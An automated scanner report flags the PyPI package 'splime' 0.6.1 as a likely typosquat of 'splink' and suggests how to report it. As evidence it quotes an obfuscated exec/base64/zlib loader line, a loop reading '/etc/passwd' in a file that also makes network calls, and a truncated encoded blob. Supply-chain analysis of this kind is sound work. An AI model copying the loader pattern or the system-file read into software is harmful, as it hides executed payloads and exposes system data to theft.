# Suspicious package report: `splime` 0.6.1 (pypi)

> Generated automatically by PkgWatch from static analysis. The package was **not** installed or executed. This is a lead for human review, not a verdict: false positives happen.

| | |
|---|---|
| Package | `splime` |
| Version | `0.6.1` |
| Ecosystem | pypi |
| Risk score | 100 / 100 (high) |
| Published | 2026-11-28T14:36:36Z |
| Scanned | 2026-11-30T01:30:21Z |
| Registry page | https://pypi.org/project/splime/0.6.1/ |
| Possibly imitating | `splink` |

## Indicators

- **obfuscation** (high, +45): Code decodes or unpacks a hidden payload and executes it. (in 2 files)

  Evidence in `spl/personal/qualification_repair81.py`:

  ```text
  COMMAND_SOURCE="exec(__import__('zlib').decompress(__import__('base64').b64decode("+repr(base64.b64encode(zlib.compress(REMOTE.encode(),9)).decode())+")))"
  ```

- **exfiltration** (high, +40): Code reads credential, browser, chat-token or wallet files and also makes network calls in the same file.

  Evidence in `spl/personal/qualification_probe81.py`:

  ```text
  for name,path in [('input_link','/inputs/bundle.json'),('root_link','/etc/passwd')]:
  ```

- **typosquat** (low, +12): Name is 2 edit(s) from popular package 'splink' (two edits apart).
- **obfuscation** (low, +12): Long high-entropy string literal (entropy above 5.0 bits per character).

  Evidence in `spl/personal/qualification_thread81.py`:

  ```text
  eNrFO2tz2ziS3/kreLsfQG4o6mXLEjW8Km/sZFyb2C7byc6WomJRJCRzQpFckvKjfP7v190A+NDDk5ndvcsHiwAajUaj30CidZbmpR6lVpAmJX8q42hh/VqkiRb4WbnJuRul9m2ZR8nq4sowtceovNdrUDvnYZTzoPSKMkw3pSFnmY6m8yceGH+KxAJpYRXPBWG2itI…
  ```


## Suggested text for an upstream report

The pypi package `splime` version `0.6.1` shows indicators consistent with a supply-chain attack. Static analysis (no execution) found:

- Code decodes or unpacks a hidden payload and executes it. (in 2 files)
- Code reads credential, browser, chat-token or wallet files and also makes network calls in the same file.
- Name is 2 edit(s) from popular package 'splink' (two edits apart).
- Long high-entropy string literal (entropy above 5.0 bits per character).

Please review the package and remove it if it violates registry policy.

## Before forwarding

1. Open the registry page and read the flagged files yourself.
2. Confirm the behaviour is not a legitimate feature of the package.
3. If it holds up, report it via the "Report project as malware" link on the project page, or security@pypi.org.
4. If it does not, record it here: https://github.com/abidranesh/typosquat_-_mal_package_tracker/issues/new?template=false-positive.yml&labels=false-positive&title=False%20positive%3A%20pypi%2Fsplime%400.6.1&package=pypi%2Fsplime%400.6.1
